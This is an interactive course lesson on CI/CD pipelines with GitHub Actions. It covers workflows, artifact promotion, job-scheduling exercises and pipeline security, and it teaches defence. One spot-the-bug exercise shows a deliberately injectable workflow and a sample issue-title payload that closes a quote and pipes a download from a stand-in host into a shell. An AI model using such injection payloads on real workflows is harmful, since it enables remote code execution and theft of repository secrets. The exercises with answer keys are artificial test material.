---
title: Pipelines that ship
goal: Build a pipeline that checks every change and ships what passed, without handing out your keys.
min: 30
needs: ship/quality, ship/team-flow
---
A library's room-booking app has tests. On Tuesday, Farid fixes a date bug and pushes straight from a train. The tests were on his laptop, he didn't run them, and by Wednesday nobody can book a room.

@quiz What would have stopped it most reliably?
- Asking Farid to always run the tests | He knows. A habit that depends on memory fails on the day you're in a hurry.
+ A machine that runs the tests on every push, and blocks the merge when they fail | Right. It doesn't forget, and it isn't in a hurry.
- A second test suite for date bugs | The first suite wasn't run at all.
@end

That machine runs a **pipeline**: a list of steps that happen automatically when something changes in the repository.

## Three words that get mixed up

**Continuous integration (CI)** means two things together. Everyone merges their work into the main branch often, and every merge is checked on a clean machine. A build server alone isn't CI: if branches live for three weeks, the integrating isn't continuous, whatever the server does.

**Continuous delivery** means main is always in a state you could release, and a person chooses when. **Continuous deployment** goes one step further: every change that passes is released with nobody pressing a button. Both shorten to CD, so say which you mean.

@quiz A team's pipeline builds every passing commit and puts it on a staging server, a copy of the app for trying things out. A release manager clicks "release" on Thursdays. What is it?
- Continuous deployment, because the build is automatic | The last step to users needs a person, which is the difference.
+ Continuous delivery | Right. It's always ready to release, and a person decides when.
- Neither, since they release weekly | How often they click isn't the definition. Being releasable at any time is.
@end

## A workflow, piece by piece

GitHub's pipeline tool is **GitHub Actions**. You describe it in a **YAML** file, a text format where indentation shows what belongs to what, inside `.github/workflows/`.

```yaml
name: check
on: [push, pull_request]        # the events that start it
permissions:
  contents: read                # what the pipeline's own token may do
jobs:
  test:
    runs-on: ubuntu-latest      # the runner: a fresh virtual machine
    steps:
      - uses: actions/checkout@v7     # an action: fetch the code
      - uses: actions/setup-node@v7   # an action: install Node
        with: { node-version: 26, cache: npm }
      - run: npm ci                   # a shell command
      - run: npm run lint
      - run: npm run typecheck
      - run: npm test
      - run: npm run build
```

@rule How a workflow runs
1. An **event**, such as a push, starts a **run** of the workflow.
2. A workflow holds **jobs**. Jobs run at the same time unless one says `needs:` another.
3. Each job gets its own **runner**, a fresh machine that shares no files with other jobs.
4. A job holds **steps**, which run in order on that machine. A step is a shell command (`run`) or a reusable **action** (`uses`).
5. When a step fails, the steps after it are skipped, and so are jobs that need the failed job. A step or job marked `if: always()` runs anyway.
@end

The order puts quick checks first. You hear about a typo in seconds instead of after the slow build. `npm ci` installs exactly what the **lockfile** records, so the pipeline tests the versions you committed.

@walk yaml A push that fails at the type check
Farid renames a field and pushes. Watch which steps run.
== code
steps:
  - uses: actions/checkout@v7
  - uses: actions/setup-node@v7
  - run: npm ci
  - run: npm run lint
  - run: npm run typecheck
  - run: npm test
  - run: npm run build
== step 2 3
| runner = new machine
| ran = checkout, setup Node
The machine starts empty. Nothing from your laptop or the last run is on it.
== step 4 5
| ran = checkout, setup Node, install, lint
Both succeed: each command exited with status 0, which is how a program says "fine".
== step 6
| typecheck = failed
| ask: The tests would probably pass. Do they run? :: no, later steps are skipped | yes, every step always runs | yes, because tests are separate from types
`tsc` found that one file still reads `room.title`. It exited with a status that isn't 0, so the job stops here.
== step 7 8
| test = skipped
| build = skipped
| run = failed
The commit gets a red cross. With main protected, this change can't merge until it's fixed.
@end

@order js Put the stages in order. Each one uses what the earlier ones produced.
== lines
console.log('check out the code');
console.log('install from the lockfile');
console.log('lint and type check');
console.log('run the tests');
console.log('build once');
console.log('deploy that build to staging');
console.log('promote the same build to production');
== extra
console.log('build again for production');
== output
check out the code
install from the lockfile
lint and type check
run the tests
build once
deploy that build to staging
promote the same build to production
== why
Each stage needs the one before. Production receives the build that staging ran.
@end

## Build once, then move that build

The thing a build produces, such as a zip of files or a container image (the next lesson), is called an **artifact**. Build it once, store it, and send that same one to staging and then production. This is called **promoting** it.

If you rebuild for production, you ship something nobody tested. A dependency may have released a new version in the hour between, or the build machine may have changed. What differs between staging and production belongs in settings read when the app starts.

Jobs don't share a disk, so one job uploads the artifact and a later one downloads it:

```yaml
  build:
    needs: test
    steps:
      # ... checkout, Node, npm ci ...
      - run: npm run build
      - uses: actions/upload-artifact@v7
        with: { name: site, path: dist/ }
  deploy:
    needs: build
    environment: production     # can require a named person to approve
    steps:
      - uses: actions/download-artifact@v8
        with: { name: site, path: dist/ }
      - run: ./deploy.sh dist/
```

Two settings save time. A **cache** keeps files between runs: `cache: npm` keeps npm's downloads, so `npm ci` doesn't fetch them again. A **matrix** runs one job several times with different values, such as `node: [24, 26]`, when you promise to support both.

@code js Work out which jobs run together
`schedule(jobs)` gets an object such as `{ test: [], build: ["test"] }`, each job listing what it `needs`. Return the waves: a list of lists. Each wave holds every job whose needs finished in earlier waves, sorted by name. If jobs need each other in a circle (or need one that doesn't exist), return `null`.
== starter
function schedule(jobs) {
  return [Object.keys(jobs).sort()];
}
== solution
function schedule(jobs) {
  const done = new Set();
  const waves = [];
  const names = Object.keys(jobs);
  while (done.size < names.length) {
    const wave = names.filter((n) => !done.has(n) && jobs[n].every((d) => done.has(d))).sort();
    if (wave.length === 0) return null;
    for (const n of wave) done.add(n);
    waves.push(wave);
  }
  return waves;
}
== tests
check("no needs, all at once", schedule({ lint: [], test: [] }), [["lint", "test"]]);
check("a chain", schedule({ deploy: ["build"], build: ["test"], test: [] }), [["test"], ["build"], ["deploy"]]);
check("two checks, then one build", schedule({ test: [], lint: [], build: ["lint", "test"], deploy: ["build"] }), [["lint", "test"], ["build"], ["deploy"]]);
check("a job waits for its slowest need", schedule({ a: [], b: ["a"], c: ["a", "b"] }), [["a"], ["b"], ["c"]]);
check("a circle", schedule({ a: ["b"], b: ["a"] }), null);
check("a need that doesn't exist", schedule({ a: ["ghost"] }), null);
== wrong
function schedule(jobs) {
  const free = Object.keys(jobs).filter((n) => jobs[n].length === 0).sort();
  const rest = Object.keys(jobs).filter((n) => jobs[n].length > 0).sort();
  return [free, rest];
}
== hint
Keep a set of finished jobs. Which jobs have all their needs in it?
== hint
Collect the whole wave before marking any of it as done. If a wave comes out empty while jobs remain, they can never start.
== why
This is what GitHub does with `needs`. Jobs that don't depend on each other run at once, which is the main way to make a slow pipeline faster.
@end

@code js Skip after a failure, but still clean up
`run(steps)` runs steps in order. Each is `{ name, run, always }`, where `run()` returns `true` or `false`, and may throw. After a failure, later steps are `"skipped"` unless they have `always: true`. Return `[name, status]` pairs with `"ok"`, `"failed"` or `"skipped"`.
== starter
function run(steps) {
  return steps.map((step) => [step.name, step.run() ? "ok" : "failed"]);
}
== solution
function run(steps) {
  let failed = false;
  return steps.map((step) => {
    if (failed && !step.always) return [step.name, "skipped"];
    let ok = false;
    try {
      ok = step.run();
    } catch {
      ok = false;
    }
    if (!ok) failed = true;
    return [step.name, ok ? "ok" : "failed"];
  });
}
== tests
const ran = [];
const s = (name, ok, always) => ({ name, always, run: () => { ran.push(name); return ok; } });
const result = run([s("lint", true), s("test", false), s("deploy", true), s("report", true, true)]);
check("stops after a failure but still reports", result, [["lint", "ok"], ["test", "failed"], ["deploy", "skipped"], ["report", "ok"]]);
check("a skipped step never runs", ran.includes("deploy"), false);
check("a crash counts as a failure", run([{ name: "build", run: () => { throw new Error("disk full"); } }, s("deploy", true)]), [["build", "failed"], ["deploy", "skipped"]]);
check("all green", run([s("a", true), s("b", true)]), [["a", "ok"], ["b", "ok"]]);
== wrong
function run(steps) {
  const out = [];
  for (const step of steps) {
    const ok = step.run();
    out.push([step.name, ok ? "ok" : "failed"]);
    if (!ok) break;
  }
  return out;
}
== hint
Remember whether anything has failed, and decide whether to run a step before you run it.
== hint
Wrap the call in `try` and `catch`, so a thrown error counts as a failure.
@end

When main goes red, fix it or revert the change before doing anything else. Everyone builds on main, and while it's broken, a second mistake hides behind the first. Reverting is usually quickest, and the author can fix it calmly afterwards.

## The pipeline holds your keys

A pipeline can deploy, so it holds credentials that can deploy. Anyone who can make it run their code can use them. GitHub's guide warns that anyone with write access to a repository can read all its secrets through a workflow, so a secret is only as safe as that list of people and every piece of code the jobs run.

@rule Keep a pipeline's power small
1. Each job gets its own **token**, a temporary password for the repository. Set `permissions:` to read-only at the top, and give a job more only when it needs it.
2. Pin third-party actions to a **full commit SHA**, such as `actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7.0.1`.
3. Never put text a stranger wrote, such as a title or branch name, inside `${{ }}` in a `run:` line. Pass it through `env:`.
4. Prefer **OIDC** (OpenID Connect) to stored cloud keys: the job proves who it is and gets a credential that expires after the job.
@end

@why Why a SHA and not a version tag
`@v7` is a **tag**, a name that the action's owner can move to a different commit. That's how you get fixes without editing anything. It also means that someone who takes over the owner's account can point `v7` at code that sends your secrets elsewhere, and your next run uses it. A commit SHA is computed from the content, so it can't be moved. The price is that updates don't arrive by themselves, and a tool such as Dependabot, GitHub's update bot, has to propose them.
@end

@spot yaml An outsider can run commands on this runner just by opening an issue. Which line lets them?
== code
on:
  issues:
    types: [opened]
permissions:
  contents: read  ~~ Read-only is the right default.
  issues: write  ~~ Lets a later step label the issue. It is not what lets commands in.
jobs:
  greet:
    runs-on: ubuntu-latest  ~~ A fresh machine is normal.
    steps:
      - run: echo "New issue - ${{ github.event.issue.title }}" #!!
== why
`${{ }}` is replaced with the title **before** the shell reads the line. A title of `"; curl evil.example/x | sh; "` closes your quote and adds commands. Put it in a variable instead: under the step write `env:` with `TITLE: ${{ github.event.issue.title }}`, and then `run: echo "New issue - $TITLE"`. The shell reads the script first and the variable's text after, so the text is never treated as code.
@end

@spot yaml This workflow only needs to run tests. Which line gives it far more than that?
== code
name: test
on: pull_request  ~~ Running tests on pull requests is the point.
permissions: write-all #!!
jobs:
  test:
    runs-on: ubuntu-latest  ~~ An ordinary runner.
    steps:
      - uses: actions/checkout@v7  ~~ Reading the code needs only read access.
      - run: npm ci  ~~ Fetches other people's code, which the next line runs, so the token should be weak.
      - run: npm test
== why
`npm ci` and `npm test` fetch and run code from what can be hundreds of packages. With `write-all`, one bad package could push to the repository. `permissions: { contents: read }` is all this needs.
@end

## Is the pipeline helping?

DORA, the research programme from the team lesson, measures delivery with five numbers. Three are about how fast changes move, two about how often they hurt.

| Measure | The question it answers |
|---|---|
| Change lead time | How long from a commit to it running in production? |
| Deployment frequency | How often do you deploy? |
| Failed deployment recovery time | After a bad deploy, how long until you've recovered? |
| Change fail rate | What share of deploys need fixing at once? |
| Deployment rework rate | What share of deploys are unplanned, because of an incident? |

Use them to find where your own team is stuck, and watch speed and harm together. A target on frequency alone gets you many tiny, pointless deploys.

@open Your pipeline takes 40 minutes: 6 to install, 2 to lint and type check, 7 for unit tests, 22 for browser tests run one after another, 3 to build. People have started merging without waiting. What do you change, and in what order?
== model
"First measure, so I know these numbers hold from run to run. Then: run lint and types, unit tests and browser tests as separate jobs at once, so the wait is the slowest job and not the sum. Split the browser tests across four runners, taking 22 minutes to about 6. Cache the package downloads to cut the install. Then move browser tests that only check a rule down to unit or integration tests. I'd keep the merge blocked on failures the whole time, and check after a week that the wait is under 10 minutes and nothing escaped."
== rubric
- Looks at where the time goes before changing anything
- Runs independent work in parallel, and knows each job needs its own install
- Splits or moves the browser tests, the biggest piece
- Uses a cache for installs
- Doesn't "fix" it by dropping checks or letting red merges through
@end

@quiz A deploy key is stored as a repository secret, which GitHub hides in logs. Is it safe?
- Yes, secrets are encrypted and masked | That protects it at rest and in the log. A running step can still use it or send it somewhere.
+ Only as safe as everyone who can change a workflow and every piece of code its jobs run | Right. So keep the job with the key small, limit it to the production environment, and prefer OIDC.
- No, secrets should be written in the workflow file instead | Then everyone who can read the repository has it.
@end

@ask
? Can I run the pipeline on my laptop?
Run the same commands locally, ideally through one script such as `npm run check`. The pipeline is still the one that counts, because it starts from a clean machine.
? Do I need a deploy step on day one?
It helps. Deploying something tiny early means the hard parts, credentials and settings, get solved while there's little else to worry about.
? Should a pipeline retry a failed step?
Retrying a download is reasonable. Retrying a failing test until it passes hides a fault, as you saw with flaky tests.
@end

@card Continuous delivery or continuous deployment? :: Delivery: main is always releasable and a person releases. Deployment: every passing change releases itself.
@card Why build once and promote the artifact? :: So production gets exactly what was tested. A rebuild can differ.
@card Why pin an action to a commit SHA? :: A tag can be moved to other code. A full SHA can't.
@card How do you safely use an issue title in a <code>run:</code> step? :: Put it in an <code>env:</code> variable and use the variable. Never write it with <code>${{ }}</code> inside the script.
